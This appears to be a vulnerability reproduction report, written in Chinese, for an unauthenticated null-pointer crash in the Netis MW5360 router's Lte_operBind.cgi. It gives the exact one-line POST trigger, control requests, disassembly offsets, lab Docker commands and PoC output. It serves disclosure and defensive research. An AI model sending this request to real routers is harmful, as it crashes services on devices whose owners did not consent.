# VULN-mw5360-91-nullderef-lteoperbind —— Netis MW5360 V1.0.1.7563 Lte_operBind.cgi 缺 mode3g4gonly 字段即空指针解引用崩溃（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi`（MIPS32-LE），`IGD_CGI_FUN_MAP` 第 9 项 `Lte_operBind.cgi` → handler `Lte_operBind`（0x41bd7c，flags=0x2，免登录）
- 类型：CWE-476 空指针解引用 —— handler 读 4 个表单字段
  `usb3gOperManual`/`usb3gplmn`/`mode3g4gonly`/`oper_mode`，只对 `usb3gplmn` 做了判空，
  随后对 `oper_mode`、`mode3g4gonly`、`usb3gOperManual` 直接 `strlen()`；`get_form_value` 缺失字段
  返回 `NULL`，`strlen(NULL)`（本触发落在 `mode3g4gonly`，0x41bef0）→ SIGSEGV
- 触发：未认证 `POST /cgi-bin/Lte_operBind.cgi`，body `usb3gplmn=1&oper_mode=1`
  （`usb3gplmn` 存在、`oper_mode` 为通过数字校验的 `1`、`mode3g4gonly` 缺失）
- 可观察现象（对照 → 触发）：
  - 对照 1：`POST Lte_operBind.cgi oper_mode=1`（缺 `usb3gplmn`）→ HTTP 200 `["1"]`，boa.log 无崩溃行
  - 对照 2：`POST Lte_operBind.cgi usb3gplmn=1&oper_mode=abc`（非数字）→ HTTP 200 `["1"]`，boa.log 无崩溃行
  - 触发：`POST Lte_operBind.cgi usb3gplmn=1&oper_mode=1` → HTTP 200 **空 body**（CGI 子进程在写响应前已死），
    `/var/log/boa.log` 新增 `./Lte_operBind.cgi(segv_handler+0x40)[0x4071d0]`（segv 行 0 → 1）；
    `GET /login.html` 仍 200（boa 自身存活）
- 证据（本目录）：
  - `evidence/VULN-mw5360-91-nullderef-lteoperbind.pcap` —— 80 帧真实抓包，sha256
    `912f29e800eda5078e82c7d5c4ed62b316e2acb00bd818033bf0349795a2d2e3`
  - `poc/vuln-mw5360-91-nullderef-lteoperbind.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告

CVSS 3.1（按实测：未认证、单请求、稳定 SIGSEGV 打掉 CGI 子进程）：
`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5（High）**
（只计稳定崩溃的 A:H；空指针解引用未体现可控写，不声称 RCE，见 §7。）

## 2. 前置条件与边界

- 不需要任何会话 Cookie：PoC 全程未带 `Cookie`，触发前用 `skk_get.cgi` 的 `routerState` 确认
  `login_flag=0`（未登录态）。`Lte_operBind.cgi` 在 `IGD_CGI_FUN_MAP` 里 flags=0x2（免登录位）。
- 不需要非默认配置：容器出厂 MIB 即可（不需要改 MIB、不需要先登录、不需要任何前置写操作）。
- 哪一层被卡住：`get_form_value`（0x407728）在参数链表里找不到字段时返回 `NULL`；
  `Lte_operBind` 只在 0x41be28 判了 `usb3gplmn`（`bnez` 空则 `["1"]` 返回），随后：
  - 0x41be74 `strlen(oper_mode)` → 0x41be8c `parse(oper_mode, len)`（数字校验）→ 非数字返回 `["1"]`；
  - 0x41beec `lw $a0, 0x2c($fp)`（`mode3g4gonly`，此时为 `NULL`）→ 0x41bef0 `jal 0x42a470`（`strlen`）
    → MIPS 上读地址 0 → SIGSEGV → 二进制自带的 `segv_handler`（0x4071d0）写一行
    `./Lte_operBind.cgi(segv_handler+0x40)[0x4071d0]` 到 `/var/log/boa.log`，CGI 子进程退出，
    boa 继续服务。
- 与已交付条目的关系：`Lte_operBind.cgi`（handler `Lte_operBind` 0x41bd7c）此前没有被任何已登记
  条目覆盖（已登记的 LTE 条目是 `lte_sendmsg.cgi` 的 sscanf 栈溢出 VULN-31；已登记的空指针条目
  是 `login_app.cgi` VULN-39、`skk_survey.cgi` VULN-40、`skk_set.cgi` 的 ipv6 字段 VULN-46、
  `lte_delmsg.cgi` VULN-90）。本条是 `Lte_operBind` 自己的缺参路径：**空指针解引用**，不是
  缓冲区溢出、不依赖长输入。
- 未验证：真实设备；`oper_mode` 存在而 `mode3g4gonly` / `usb3gOperManual` 缺失的其它组合
  （静态上同样落到同一组 `strlen(NULL)`，本轮只实测 `mode3g4gonly` 缺失这一形状）；RCE（见 §7）。

## 3. 复现环境

- 镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
  （`docker images` 自发现，tag `:1.0.1.7563`；镜像命名空间前缀按脱敏规则不写出）
- 固件：`MW5360_V1.0.1.7563.bin`，sha256 `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
  （解包出的厂商 rootfs 原样入镜像；`/bin/netis.cgi` 是保留 argv[0] 的 host wrapper，实际执行
  未改动的 vendor `/bin/netis.cgi.mips`，MIPS32-LE/uClibc，qemu-mipsel-static 11.1.2）
- 容器启动：`docker run -itdP --name mw5360_w7e7 netis-mw5360:1.0.1.7563`（镜像名按 `docker images`
  自发现，tag `:1.0.1.7563`），`docker port mw5360_w7e7 80/tcp` 得宿主端口 56663
- 容器内观测（lab 特有）：`docker exec mw5360_w7e7 /hostbin/busybox sh -c "cat /var/log/boa.log"`
  读取崩溃行（qemu 的 stderr 也写在同一文件）。真实设备上对应的是进程/内核崩溃日志。
  PoC 通过 `docker ps` 按端口反查容器名，属于 lab 辅助步。

## 4. 复现步骤（可重跑）

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
# 0) macOS 的垫片（kit 需要 GNU timeout）
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 起全新容器（基线要求：boa.log 无 segv_handler 行）
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E ':1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_w7e7 "$IMG"
PORT=$(docker port mw5360_w7e7 80/tcp | sed 's/.*://')
# 等 /login.html 返回 200

# 2) 手动跑 PoC
python3 poc/vuln-mw5360-91-nullderef-lteoperbind.py --target http://127.0.0.1:$PORT

# 3) 一体化抓包 + 严格验证（另一个全新容器）
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-91-nullderef-lteoperbind.py \
    --target http://127.0.0.1:$PORT2 --cve VULN-mw5360-91-nullderef-lteoperbind \
    --iface lo0 --capture-port $PORT2 --max-secs 30 --update-manifest
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-91-nullderef-lteoperbind.pcap`，80 帧，sha256
  `912f29e800eda5078e82c7d5c4ed62b316e2acb00bd818033bf0349795a2d2e3`
- 本次运行 nonce：`RV-028c38d557f3e071d2d87eef`（5 个请求都带 `X-Repro-Nonce` 头，
  PCAP 原始字节里可检索到 5 次，repro-verify 已校验）
- 逐流摘要（`tshark -d tcp.port==56663,http -Y http`，帧号 / 相对时间）：
  - frame 5 t=0.00: `GET /cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState`
    → frame 23 t=0.32: 200（`login_flag`:`0`，未登录）
  - frame 32 t=0.35: `POST /cgi-bin/Lte_operBind.cgi`（对照 1，Content-Length 11：`oper_mode=1`）
    → frame 37 t=0.46: 200，body `["1"]`
  - frame 47 t=0.73: `POST /cgi-bin/Lte_operBind.cgi`（对照 2，Content-Length 25：
    `usb3gplmn=1&oper_mode=abc`）→ frame 51 t=3.83: 200，body `["1"]`
  - frame 60 t=4.06: `POST /cgi-bin/Lte_operBind.cgi`（触发，Content-Length 23：
    `usb3gplmn=1&oper_mode=1`）→ frame 64 t=7.17: 200，body **为空**
  - frame 73 t=7.40: `GET /login.html` → frame 75 t=7.40: 200（5107 字节，boa 仍活着）
  - 全部从 127.0.0.1 临时端口发往 127.0.0.1:56663

### 5.2 关键响应 / 日志

PoC 在本条抓包 run 上的输出（同 nonce）：

```
[PASS] baseline: boa.log has no segv_handler line: segv_lines=0
[PASS] unauthenticated context: skk_get routerState login_flag=0 (no cookie): HTTP 200 login_flag=0
[PASS] control: POST Lte_operBind.cgi oper_mode=1 (usb3gplmn absent) -> ["1"], no segv: HTTP 200 body='["1"]' segv_lines=0
[PASS] control: POST usb3gplmn=1&oper_mode=abc (non-digit) -> ["1"], no segv: HTTP 200 body='["1"]' segv_lines=0
trigger POST /cgi-bin/Lte_operBind.cgi usb3gplmn=1&oper_mode=1 -> HTTP 200 body='' new_segv=['./Lte_operBind.cgi(segv_handler+0x40)[0x4071d0]']
[PASS] trigger: POST Lte_operBind.cgi usb3gplmn=1&oper_mode=1 returns HTTP 200 empty body: HTTP 200 body=''
[PASS] trigger: boa.log gains one ./Lte_operBind.cgi(segv_handler+0x40)[0x4071d0] line: segv_lines 0->1 new=['./Lte_operBind.cgi(segv_handler+0x40)[0x4071d0]']
[PASS] after: /login.html still answers 200 (boa alive): HTTP 200
```

### 5.3 静态依据（netis.cgi.mips）

- `IGD_CGI_FUN_MAP` 0x43a8c0 第 9 项：`Lte_operBind.cgi`（串 0x4255f4）→ 0x41bd7c，flags=2（免登录）。
- `Lte_operBind`（0x41bd7c）：
  - 0x41bdc8–0x41be1c：`get_form_value(params, X)` 四次，字段名串分别是
    `usb3gOperManual`（0x428b50 → `$fp+0x28`）、`usb3gplmn`（0x428b60 → `$fp+0x24`）、
    `mode3g4gonly`（0x428b6c → `$fp+0x2c`）、`oper_mode`（0x428b7c → `$fp+0x3c`）；
  - 0x41be28–0x41be50：只对 `usb3gplmn`（`$fp+0x24`）做 `bnez` 判空，空则
    `printf("[\"%d\"]", 1)`（0x428b88）→ `["1"]` 并返回；
  - 0x41be74–0x41be90：`strlen(oper_mode)` → `parse(oper_mode, len)`（0x41bcd0，逐字符判 0x30..0x39），
    非数字 → `["1"]` 返回；
  - 0x41beec：`lw $a0, 0x2c($fp)`（`mode3g4gonly`）；0x41bef0：`jal 0x42a470`（`strlen`）——`NULL`
    时读地址 0 → SIGSEGV；
  - 同一函数后段 0x41bf78（`strlen(usb3gOperManual)`）、0x41bf04（`parse(mode3g4gonly)`）等同样
    未判空（`usb3gOperManual` / `mode3g4gonly` 任一缺失都会走到 `strlen(NULL)`）。
  - 只有四字段都给出且合法才会越过这些 strlen 进入 `lte_putAtCmdQueue` / `Register_PLMN` 等调用
    （lab 无 NetisDaemon 消费队列，实测会阻塞）。
- `get_form_value`（0x407728）缺失字段返回 `NULL`——同一套判断在其它 handler 里都有逐字段判空
  （如 `lte_sendDraftMsg` 0x41dee0 先判 `id`；`lte_sendmsg` 0x41e120 先判 phone+msg），
  `Lte_operBind` 只判了 4 个字段中的 1 个。
- `segv_handler` 的落盘格式 `./<argv0>(segv_handler+0x40)[0x4071d0]` 直接出现在 boa.log
  （argv0 保留 URL 里的原始大小写 `Lte_operBind.cgi`）。

### 5.4 MANIFEST 登记

`repro-verify.sh ... --update-manifest` 写入：verdict=PASS、pcap 帧数 80、pcap_sha256
`912f29e800eda5078e82c7d5c4ed62b316e2acb00bd818033bf0349795a2d2e3`、
nonce `RV-028c38d557f3e071d2d87eef`、verified_at 由脚本生成。

## 6. 对照表

| # | 请求 | 参数 | HTTP | body | boa.log segv 行 |
|---|---|---|---|---|---|
| 1 | GET skk_get.cgi?app=routerState | 无 Cookie | 200 | login_flag=0 | 0 |
| 2 | POST Lte_operBind.cgi | `oper_mode=1`（缺 usb3gplmn） | 200 | `["1"]` | 0 |
| 3 | POST Lte_operBind.cgi | `usb3gplmn=1&oper_mode=abc`（非数字） | 200 | `["1"]` | 0 |
| 4 | POST Lte_operBind.cgi | `usb3gplmn=1&oper_mode=1`（缺 mode3g4gonly） | 200 | 空 | **+1** `./Lte_operBind.cgi(segv_handler+0x40)[0x4071d0]` |
| 5 | GET login.html | — | 200 | 5107 字节 | 不变（boa 存活） |

## 7. 没测的部分

- 没在真实设备上验证；`/var/log/boa.log` 的观测依赖 lab 镜像的 `docker exec`。
- 没有尝试把空指针解引用转成可控写/代码执行：`strlen(NULL)` 的读地址固定为 0，
  不提供可控内存访问，不声称 RCE。
- 只实测了 `mode3g4gonly` 缺失这一触发形状；`usb3gOperManual` 缺失（`strlen(NULL)` 于
  0x41bf78）按静态分析同样成立，未单独抓包。
- 四字段齐全的请求在 lab 中会阻塞（`lte_putAtCmdQueue` 的消费方 NetisDaemon 不在镜像里运行），
  因此没有继续测 `Register_PLMN` 之后是否有更深问题。
- 没有测试 `usb3gplmn` 与 `oper_mode` 均为超长数字串时的路径（`parse` 只校验字符是数字，
  不限长度；后续 `atoi` 取整数）。
